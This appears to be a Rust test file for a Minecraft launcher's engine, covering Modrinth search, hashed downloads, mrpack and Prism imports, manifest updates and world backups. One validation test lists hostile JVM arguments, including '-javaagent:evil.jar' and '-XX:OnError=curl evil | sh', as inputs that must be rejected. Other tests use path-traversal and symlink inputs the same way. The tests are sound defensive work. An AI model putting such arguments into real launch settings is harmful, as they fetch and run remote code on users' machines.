#[tokio::test]
async fn download_fixture_limits_cache_hash_and_cancellation() {
	let (dir, e) = engine().await;
	e.downloads
		.fixture("https://cdn.modrinth.com/x", b"bytes".to_vec());
	let op = e.begin("download", None);
	assert!(
		e.downloads
			.bytes("https://cdn.modrinth.com/x", 4, &op)
			.await
			.is_err()
	);
	let path = dir.path().join("x");
	assert!(
		e.downloads
			.file("https://cdn.modrinth.com/x", &path, "00", "sha256", 5, &op)
			.await
			.is_err()
	);
	assert!(!path.exists());
	e.downloads
		.file(
			"https://cdn.modrinth.com/x",
			&path,
			&hex::encode(Sha256::digest(b"bytes")),
			"sha256",
			5,
			&op,
		)
		.await
		.unwrap();
	e.cancel(&op.id()).unwrap();
	assert!(matches!(
		e.downloads
			.bytes("https://cdn.modrinth.com/x", 10, &op)
			.await,
		Err(Error::Cancelled)
	));
}

#[tokio::test]
async fn catalog_filters_become_modrinth_facets() {
	let (_dir, e) = engine().await;
	let mut url = reqwest::Url::parse("https://api.modrinth.com/v2/search").unwrap();
	url.query_pairs_mut()
		.append_pair("query", "")
		.append_pair(
			"facets",
			r#"[["project_type:mod"],["versions:1.21.1","versions:1.20.1"],["categories:fabric","categories:quilt"],["categories:magic"],["categories:mobs"],["categories!=cursed"],["project_id!=AANobbMI"],["client_side:optional","client_side:required"],["server_side:optional","server_side:unsupported"],["open_source:true"]]"#,
		)
		.append_pair("index", "relevance")
		.append_pair("offset", "0")
		.append_pair("limit", "20");
	fixture(
		&e,
		url.as_str(),
		&json!({"hits":[],"offset":0,"total_hits":7}),
	);
	let request = json!({
		"game_versions": ["1.21.1", "1.20.1"],
		"loaders": ["fabric", "quilt"],
		"categories": ["magic", "mobs"],
		"excluded_categories": ["cursed"],
		"excluded_projects": ["AANobbMI"],
		"environments": ["client"],
		"open_source": true,
	});
	let found = e
		.search(serde_json::from_value(request).unwrap())
		.await
		.unwrap();
	assert_eq!(found.total_hits, 7);
	for bad in [
		json!({"excluded_projects": ["../project"]}),
		json!({"categories": vec!["magic"; 151]}),
	] {
		assert!(
			e.search(serde_json::from_value(bad).unwrap())
				.await
				.is_err()
		);
	}
}
#[tokio::test]
async fn categories_keep_their_group_and_leave_out_loaders() {
	let (_dir, e) = engine().await;
	fixture(
		&e,
		"https://api.modrinth.com/v2/tag/category",
		&json!([
			{"name":"16x","project_type":"resourcepack","header":"resolutions"},
			{"name":"magic","project_type":"mod","header":"categories"},
			{"name":"fabric","project_type":"mod","header":"modloader"},
		]),
	);
	let tags = e.categories("resourcepack").await.unwrap();
	assert_eq!(tags.len(), 1);
	assert_eq!(
		(tags[0].name.as_str(), tags[0].header.as_str()),
		("16x", "resolutions")
	);
	assert_eq!(e.categories("mod").await.unwrap().len(), 1);
}
#[tokio::test]
async fn public_search_and_compatible_version_fixture() {
	let (_dir, e) = engine().await;
	let mut url = reqwest::Url::parse("https://api.modrinth.com/v2/search").unwrap();
	url.query_pairs_mut().append_pair("query","sodium").append_pair("facets",r#"[["project_type:mod"],["versions:1.20.1"],["categories:fabric"],["categories:optimization"]]"#).append_pair("index","downloads").append_pair("offset","20").append_pair("limit","20");
	fixture(
		&e,
		url.as_str(),
		&json!({"hits":[{"project_id":"main","title":"Fixture"}],"offset":20,"total_hits":21}),
	);
	let results=e.search(serde_json::from_value(json!({"query":"sodium","kind":"mod","game_version":"1.20.1","loader":"fabric","category":"optimization","sort":"downloads","offset":20})).unwrap()).await.unwrap();
	assert_eq!(results.total_hits, 21);
	assert_eq!(results.hits[0]["title"], "Fixture");
	let v = version("main1", "main", b"jar", vec![]);
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version?game_versions=%5B%221.20.1%22%5D&loaders=%5B%22fabric%22%5D",
		&json!([v]),
	);
	let versions = e
		.versions("main", Some("1.20.1"), Some("fabric"))
		.await
		.unwrap();
	assert!(crate::content::compatible(
		&versions[0],
		"1.20.1",
		Loader::Fabric,
		"mod"
	));
	assert!(!crate::content::compatible(
		&versions[0],
		"1.20.1",
		Loader::Forge,
		"mod"
	));
}
#[tokio::test]
async fn preserved_manifest_file_becomes_unmanaged_and_server_preferences_survive() {
	let (_dir, e) = engine().await;
	configure(&e).await;
	let mut v1 = manifest("1", &[("config/preferences.json", b"default")]);
	v1["files"][0]["updatePolicy"] = json!("preserve");
	v1["servers"] = json!([{"name":"Urod","address":"play.example.com:25565"}]);
	install_manifest(&e, &v1, &[("config/preferences.json", b"default")]);
	let i = e
		.install_edition_files("urod-server", "stable", &e.begin("install", None))
		.await
		.unwrap();
	let root = Path::new(&i.directory);
	let servers = tokio::fs::read(root.join("servers.dat")).await.unwrap();
	assert_eq!(&servers[..3], &[10, 0, 0]);
	assert!(servers.windows(16).any(|s| s == b"play.example.com"));
	tokio::fs::write(root.join("servers.dat"), b"player server preferences")
		.await
		.unwrap();
	tokio::fs::write(root.join("config/preferences.json"), b"user preference")
		.await
		.unwrap();
	let mut v2 = manifest("2", &[]);
	v2["servers"] = json!([{"name":"Updated","address":"new.example.com"}]);
	install_manifest(&e, &v2, &[]);
	let plan = e.check_edition_update(&i.id, "stable").await.unwrap();
	assert!(plan.removed.is_empty());
	assert!(plan.conflicts.is_empty());
	e.apply_edition_update(&i.id, "stable", &e.begin("update", None))
		.await
		.unwrap();
	assert_eq!(
		tokio::fs::read(root.join("config/preferences.json"))
			.await
			.unwrap(),
		b"user preference"
	);
	assert_eq!(
		tokio::fs::read(root.join("servers.dat")).await.unwrap(),
		b"player server preferences"
	);
	assert!(!e.content(&i.id).await.unwrap()[0].managed);
}
#[tokio::test]
async fn mrpack_symlink_and_absolute_path_rejected() {
	let (dir, e) = engine().await;
	let path = dir.path().join("symlink.mrpack");
	let mut writer = zip::ZipWriter::new(std::fs::File::create(&path).unwrap());
	let opts = zip::write::SimpleFileOptions::default();
	writer.start_file("modrinth.index.json", opts).unwrap();
	writer
		.write_all(&serde_json::to_vec(&index()).unwrap())
		.unwrap();
	writer.add_symlink("overrides/link", "/tmp", opts).unwrap();
	writer.finish().unwrap();
	assert!(
		e.import_pack(&path, "Symlink", &e.begin("import", None))
			.await
			.is_err()
	);
	pack(&path, index(), &[("/absolute", b"payload")]);
	assert!(
		e.import_pack(&path, "Absolute", &e.begin("import", None))
			.await
			.is_err()
	);
}
#[test]
fn remote_manifest_rejects_java_agent_shell_hooks_and_missing_loader() {
	for argument in [
		"-javaagent:evil.jar",
		"-XX:OnError=curl evil | sh",
		"-XX:OnOutOfMemoryError=command",
		"-cp",
		"@args.txt",
	] {
		let mut value = manifest("1", &[]);
		value["launch"] = json!({"jvmArgs":[argument]});
		let parsed: EditionManifest = serde_json::from_value(value).unwrap();
		assert!(
			crate::editions::validate_manifest(&parsed, "urod-server", "stable").is_err(),
			"{argument}"
		);
	}
	let mut value = manifest("1", &[]);
	value["loader"] = json!({"kind":"fabric","version":null});
	assert!(
		crate::editions::validate_manifest(
			&serde_json::from_value(value).unwrap(),
			"urod-server",
			"stable"
		)
		.is_err()
	);
}

#[tokio::test]
async fn mod_channels_require_explicit_beta_and_update_remains_compatible() {
	let (_dir, e) = engine().await;
	let i = e
		.create_instance(create("Channels", Loader::Fabric))
		.await
		.unwrap();
	let stable = version("main1", "main", b"stable", vec![]);
	let mut beta = version("main2", "main", b"beta", vec![]);
	beta["version_type"] = json!("beta");
	install_version(&e, &stable, b"stable");
	install_version(&e, &beta, b"beta");
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version",
		&json!([beta, stable]),
	);
	let request = ContentInstall {
		instance_id: i.id.clone(),
		project_id: "main".into(),
		version_id: None,
		kind: "mod".into(),
	};
	e.install_content(request.clone(), &e.begin("install", None))
		.await
		.unwrap();
	assert_eq!(
		e.content(&i.id).await.unwrap()[0].version_id.as_deref(),
		Some("main1")
	);
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version?game_versions=%5B%221.20.1%22%5D&loaders=%5B%22fabric%22%5D",
		&json!([beta, stable]),
	);
	assert!(e.check_content_updates(&i.id).await.unwrap().is_empty());
	assert_eq!(
		e.check_content_updates_for_channel(&i.id, "beta")
			.await
			.unwrap()[0]
			.next_version,
		"main2"
	);
	let mut explicit = request.clone();
	explicit.version_id = Some("main2".into());
	assert!(
		e.install_content(explicit.clone(), &e.begin("install", None))
			.await
			.is_err()
	);
	e.update_content_for_channel(&i.id, &[], "beta", &e.begin("update", None))
		.await
		.unwrap();
	assert_eq!(
		e.content(&i.id).await.unwrap()[0].version_id.as_deref(),
		Some("main2")
	);
	assert!(
		e.check_content_updates_for_channel(&i.id, "dev")
			.await
			.is_err()
	);
}

#[tokio::test]
async fn streamed_pack_overrides_are_case_safe_and_client_specific() {
	let (dir, e) = engine().await;
	let path = dir.path().join("overrides.mrpack");
	pack(
		&path,
		index(),
		&[
			("client-overrides/config/test.json", b"client"),
			("overrides/config/test.json", b"common"),
		],
	);
	let i = e
		.import_pack(&path, "Overrides", &e.begin("import", None))
		.await
		.unwrap();
	assert_eq!(
		tokio::fs::read(Path::new(&i.directory).join("config/test.json"))
			.await
			.unwrap(),
		b"client"
	);
	pack(
		&path,
		index(),
		&[
			("overrides/mods/A.jar", b"a"),
			("overrides/mods/a.jar", b"b"),
		],
	);
	assert!(
		e.import_pack(&path, "Unsafe Windows collision", &e.begin("import", None))
			.await
			.is_err()
	);
	let op = e.begin("import", None);
	let future = e.import_pack(&path, "Size probe", &op);
	fn assert_send<T: Send>(_: &T) {}
	assert_send(&future);
	let size = std::mem::size_of_val(&future);
	assert!(
		size < 256 * 1024,
		"import future is too large for portable executor stacks: {size}"
	);
}

#[tokio::test]
async fn imported_mod_hash_identification_is_verified_compatible_and_graceful_for_unknown_files() {
	let (dir, e) = engine().await;
	let path = dir.path().join("identify.mrpack");
	let mut pack_index = index();
	pack_index["dependencies"]["fabric-loader"] = json!("0.16.0");
	pack(
		&path,
		pack_index,
		&[
			("overrides/mods/known.jar", b"known"),
			("overrides/mods/unknown.jar", b"unknown"),
			("overrides/mods/forge.jar", b"forge"),
		],
	);
	let i = e
		.import_pack(&path, "Identify", &e.begin("import", None))
		.await
		.unwrap();
	let known = version("main1", "main", b"known", vec![]);
	let next = version("main2", "main", b"updated", vec![]);
	let mut forge = version("forge1", "forge", b"forge", vec![]);
	forge["loaders"] = json!(["forge"]);
	let mut response = serde_json::Map::new();
	response.insert(crate::download::hash(b"known"), known);
	response.insert(crate::download::hash(b"forge"), forge);
	fixture(
		&e,
		"POST https://api.modrinth.com/v2/version_files",
		&Value::Object(response),
	);
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version?game_versions=%5B%221.20.1%22%5D&loaders=%5B%22fabric%22%5D",
		&json!([next]),
	);
	let updates = e.check_content_updates(&i.id).await.unwrap();
	assert_eq!(updates.len(), 1);
	assert_eq!(updates[0].next_version, "main2");
	assert_eq!(
		e.downloads
			.fixture_count("POST https://api.modrinth.com/v2/version_files"),
		1
	);
	let installed = e.content(&i.id).await.unwrap();
	let identified = installed
		.iter()
		.find(|x| x.path == "mods/known.jar")
		.unwrap();
	assert_eq!(identified.project_id.as_deref(), Some("main"));
	assert_eq!(identified.version_id.as_deref(), Some("main1"));
	assert_eq!(identified.version_number.as_deref(), Some("main1"));
	for item in installed.iter().filter(|x| x.path != "mods/known.jar") {
		assert!(item.project_id.is_none());
		assert!(item.version_number.is_none());
	}
	assert_eq!(
		tokio::fs::read(Path::new(&i.directory).join("mods/known.jar"))
			.await
			.unwrap(),
		b"known"
	);
}

#[tokio::test]
async fn instance_counts_include_disabled_mods_but_not_resource_packs() {
	let (_directory, engine) = engine().await;
	let a = engine
		.create_instance(create("a", Loader::Vanilla))
		.await
		.unwrap();
	let b = engine
		.create_instance(create("b", Loader::Vanilla))
		.await
		.unwrap();
	for (id, kind, enabled) in [
		("one", "mod", true),
		("two", "mod", false),
		("three", "resourcepack", true),
	] {
		engine
			.save_content(&[InstalledContent {
				id: id.into(),
				instance_id: a.id.clone(),
				project_id: None,
				version_id: None,
				name: id.into(),
				kind: kind.into(),
				path: id.into(),
				sha512: String::new(),
				enabled,
				managed: false,
				source_url: None,
				version_number: None,
			}])
			.await
			.unwrap();
	}
	let list = engine.instances().await.unwrap();
	assert_eq!(list.iter().find(|i| i.id == a.id).unwrap().mod_count, 2);
	assert_eq!(list.iter().find(|i| i.id == b.id).unwrap().mod_count, 0);
}

#[tokio::test]
#[ignore = "Repeatable local comparison of instance listing, no network"]
async fn benchmark_instance_listing() {
	let (_directory, engine) = engine().await;
	for n in 0..100 {
		let instance = engine
			.create_instance(create(&format!("bench-{n}"), Loader::Vanilla))
			.await
			.unwrap();
		let contents: Vec<_> = (0..50)
			.map(|m| InstalledContent {
				id: format!("{n}-{m}"),
				instance_id: instance.id.clone(),
				project_id: None,
				version_id: None,
				name: format!("mod-{m}"),
				kind: "mod".into(),
				path: format!("mods/{m}.jar"),
				sha512: String::new(),
				enabled: true,
				managed: false,
				source_url: None,
				version_number: None,
			})
			.collect();
		engine.save_content(&contents).await.unwrap();
	}
	let start = std::time::Instant::now();
	for _ in 0..20 {
		let rows: Vec<String> =
			sqlx::query_scalar("SELECT data FROM launcher_instances ORDER BY id")
				.fetch_all(&engine.pool)
				.await
				.unwrap();
		for row in rows {
			let instance: Instance = serde_json::from_str(&row).unwrap();
			assert_eq!(
				engine
					.content(&instance.id)
					.await
					.unwrap()
					.iter()
					.filter(|c| c.kind == "mod")
					.count(),
				50
			);
		}
	}
	let before = start.elapsed();
	let start = std::time::Instant::now();
	for _ in 0..20 {
		let instances = engine.instances().await.unwrap();
		assert_eq!(instances.len(), 100);
		assert!(instances.iter().all(|i| i.mod_count == 50));
	}
	eprintln!(
		"100 instances, 5000 mods, 20 listings: original={before:?}, grouped={:?}",
		start.elapsed()
	);
}
#[tokio::test]
async fn details_survive_other_saves_and_duplicates_keep_worlds() {
	let (_dir, e) = engine().await;
	let mut request = create("Library", Loader::Vanilla);
	request.jvm_args = " -XX:+UseG1GC ".into();
	let instance = e.create_instance(request.clone()).await.unwrap();
	assert_eq!(instance.jvm_args, "-XX:+UseG1GC");
	request.jvm_args = "-javaagent:evil.jar".into();
	assert!(e.edit_instance(&instance.id, request).await.is_err());
	let details = crate::InstanceDetails {
		favorite: true,
		group: Some("  Друзья ".into()),
		notes: "сид 42".into(),
	};
	e.set_instance_details(&instance.id, details).await.unwrap();
	// An installation that started earlier saves its own older copy of the record.
	e.save_instance(&instance).await.unwrap();
	let saved = e.instances().await.unwrap().remove(0);
	assert!(saved.details.favorite);
	assert_eq!(saved.details.group.as_deref(), Some("Друзья"));

	let world = Path::new(&instance.directory).join("saves/Мир");
	std::fs::create_dir_all(&world).unwrap();
	std::fs::write(world.join("level.dat"), b"level").unwrap();
	let copy = e.duplicate_instance(&instance.id, "Copy").await.unwrap();
	assert_eq!(copy.details.notes, "сид 42");
	assert!(!copy.details.favorite);
	assert_eq!(copy.jvm_args, "-XX:+UseG1GC");
	assert!(
		Path::new(&copy.directory)
			.join("saves/Мир/level.dat")
			.is_file()
	);

	let backups = e.backup_world(&instance.id, "Мир").await.unwrap();
	assert_eq!(backups[0].world, "Мир");
	assert_eq!(
		e.restore_world(&instance.id, &backups[0].file)
			.await
			.unwrap(),
		"Мир (2)"
	);
	e.delete_world(&instance.id, "Мир").await.unwrap();
	assert_eq!(e.worlds(&instance.id).await.unwrap().len(), 1);
	assert!(e.backup_world(&instance.id, "../Мир").await.is_err());
	assert!(e.restore_world(&instance.id, "../x--1.zip").await.is_err());
	assert!(e.storage_usage().await.unwrap().trash > 0);
	e.empty_trash().await.unwrap();
	assert_eq!(e.storage_usage().await.unwrap().trash, 0);
}
#[tokio::test]
async fn server_list_is_created_changed_and_checked() {
	let (_dir, e) = engine().await;
	let id = e
		.create_instance(create("Servers", Loader::Vanilla))
		.await
		.unwrap()
		.id;
	assert!(e.servers(&id).await.unwrap().is_empty());
	e.add_server(&id, "Дом 🏠", "example.org").await.unwrap();
	let servers = e.add_server(&id, "", "127.0.0.1:25566").await.unwrap();
	assert_eq!(servers[1].name, "127.0.0.1:25566");
	assert!(e.add_server(&id, "x", "bad address").await.is_err());
	assert!(e.remove_server(&id, 0, "127.0.0.1:25566").await.is_err());
	let servers = e.remove_server(&id, 0, "example.org").await.unwrap();
	assert_eq!(servers.len(), 1);
}
#[tokio::test]
async fn local_and_untracked_files_become_content() {
	let (dir, e) = engine().await;
	let instance = e
		.create_instance(create("Files", Loader::Fabric))
		.await
		.unwrap();
	let jar = |path: &Path| {
		let mut writer = zip::ZipWriter::new(std::fs::File::create(path).unwrap());
		writer
			.start_file("fabric.mod.json", zip::write::SimpleFileOptions::default())
			.unwrap();
		std::io::Write::write_all(&mut writer, b"{}").unwrap();
		writer.finish().unwrap();
	};
	let source = dir.path().join("мод.jar");
	jar(&source);
	let op = e.begin("add_files", Some(&instance.id));
	let added = e
		.add_local_files(&instance.id, std::slice::from_ref(&source), &op)
		.await
		.unwrap();
	assert_eq!(added[0].path, "mods/мод.jar");
	assert!(source.is_file());
	assert!(
		e.add_local_files(&instance.id, &[source], &op)
			.await
			.is_err()
	);
	let mods = Path::new(&instance.directory).join("mods");
	jar(&mods.join("manual.jar.disabled"));
	assert_eq!(e.find_untracked_content(&instance.id).await.unwrap(), 1);
	assert_eq!(e.find_untracked_content(&instance.id).await.unwrap(), 0);
	let manual = e
		.content(&instance.id)
		.await
		.unwrap()
		.into_iter()
		.find(|item| item.name == "manual.jar")
		.unwrap();
	assert!(!manual.enabled);
	e.toggle_content(&manual.id, true).await.unwrap();
	assert!(mods.join("manual.jar").is_file());
}
#[tokio::test]
async fn prism_export_becomes_an_instance() {
	let (dir, e) = engine().await;
	let path = dir.path().join("prism.zip");
	let mut writer = zip::ZipWriter::new(std::fs::File::create(&path).unwrap());
	for (name, body) in [
		(
			"mmc-pack.json",
			r#"{"components":[{"uid":"net.minecraft","version":"1.20.1"},{"uid":"net.fabricmc.fabric-loader","version":"0.16.5"}]}"#,
		),
		("instance.cfg", "name=From Prism\n"),
		(".minecraft/mods/a.jar", "jar"),
		(".minecraft/saves/World/level.dat", "level"),
	] {
		writer
			.start_file(name, zip::write::SimpleFileOptions::default())
			.unwrap();
		std::io::Write::write_all(&mut writer, body.as_bytes()).unwrap();
	}
	writer.finish().unwrap();
	let instance = e
		.import_pack(&path, "", &e.begin("import", None))
		.await
		.unwrap();
	assert_eq!(instance.name, "From Prism");
	assert_eq!(instance.game_version, "1.20.1");
	let root = Path::new(&instance.directory);
	assert!(root.join("mods/a.jar").is_file());
	assert!(root.join("saves/World/level.dat").is_file());
}
